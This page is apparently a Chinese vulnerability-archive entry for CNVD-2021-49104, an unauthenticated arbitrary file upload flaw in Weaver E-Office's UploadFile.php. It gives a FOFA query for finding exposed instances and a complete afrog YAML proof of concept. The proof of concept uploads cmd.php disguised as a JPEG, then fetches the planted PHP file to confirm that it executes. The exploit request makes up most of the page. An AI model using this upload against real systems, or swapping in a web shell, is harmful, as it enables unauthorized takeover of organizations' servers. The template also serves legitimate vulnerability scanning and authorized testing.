---
title: 'CNVD-2021-49104: 泛微OA E-Office UploadFile.php 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-49104.yaml
biupoc_url: https://poc.biu.life/ti/8P3FjWg4VgMZi5qh9ZdBxAowKtSPuGcyBndSiepWcaI4q6Jgb6ZJt2d8-SlDHRZ3b7P2hgEzSuBWkM72RZksJWhWnjv3tJZmumYhQdbx5W0u-63cVcQNSzZn6_t-eUQCzob9naQ
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-49104
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-UploadFile.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E-CNVD-2021-49104.md
- https://www.cnblogs.com/pursue-security/p/17677400.html
- https://blog.csdn.net/qq_34780861/article/details/138106085
- https://ta0ing.github.io/article/b8b3650.html
- https://developer.aliyun.com/article/824786
- https://www.cnblogs.com/bflw/p/15618444.html
- https://cloud.tencent.com/developer/article/2118444
- https://blog.csdn.net/dreamthe/article/details/121729226
- https://www.cnblogs.com/hmesed/p/16243860.html
- https://blog.51cto.com/libai/4967027
- https://github.com/k3rwin/CNVD-2021-49104
- https://github.com/novysodope/CNVD-2021-49104
- https://github.com/M0ge/CNVD-2021-49104-Fanwei-Eoffice-fileupload
---

# CNVD-2021-49104: 泛微OA E-Office UploadFile.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8P3FjWg4VgMZi5qh9ZdBxAowKtSPuGcyBndSiepWcaI4q6Jgb6ZJt2d8-SlDHRZ3b7P2hgEzSuBWkM72RZksJWhWnjv3tJZmumYhQdbx5W0u-63cVcQNSzZn6_t-eUQCzob9naQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

在/general/index/UploadFile.php中上传文件过滤不严格导致允许无限制地上传文件，攻击者可以通过该漏洞直接获取网站权限fofa: app="泛微-协同办公OA" || app="Weaver-OA"

## PoC

```yaml
id: CNVD-2021-49104

info:
  name: 泛微OA E-Office UploadFile.php 任意文件上传漏洞
  author: zan8in
  severity: critical
  description: |-
    在/general/index/UploadFile.php中上传文件过滤不严格导致允许无限制地上传文件，攻击者可以通过该漏洞直接获取网站权限
    fofa: app="泛微-协同办公OA" || app="Weaver-OA"
  reference:
    - https://www.cnvd.org.cn/patchInfo/show/270651
  tags: cnvd,cnvd2021,unauth,upload,general
  created: 2021/10/23

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo&userId=
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"Filedata\"; filename=\"cmd.php\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        <?php phpinfo();?>\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /images/logo/logo-eoffice.php
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_cnvd-2021-49104-泛微oa-e-office-uploadfile-php-任意文件上传漏洞.yaml`](../../pocs/2025/2025_cnvd-2021-49104-泛微oa-e-office-uploadfile-php-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-49104.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-49104
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-UploadFile.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E-CNVD-2021-49104.md
- https://www.cnblogs.com/pursue-security/p/17677400.html
- https://blog.csdn.net/qq_34780861/article/details/138106085
- https://ta0ing.github.io/article/b8b3650.html
- https://developer.aliyun.com/article/824786
- https://www.cnblogs.com/bflw/p/15618444.html
- https://cloud.tencent.com/developer/article/2118444
- https://blog.csdn.net/dreamthe/article/details/121729226
- https://www.cnblogs.com/hmesed/p/16243860.html
- https://blog.51cto.com/libai/4967027
- https://github.com/k3rwin/CNVD-2021-49104
- https://github.com/novysodope/CNVD-2021-49104
- https://github.com/M0ge/CNVD-2021-49104-Fanwei-Eoffice-fileupload
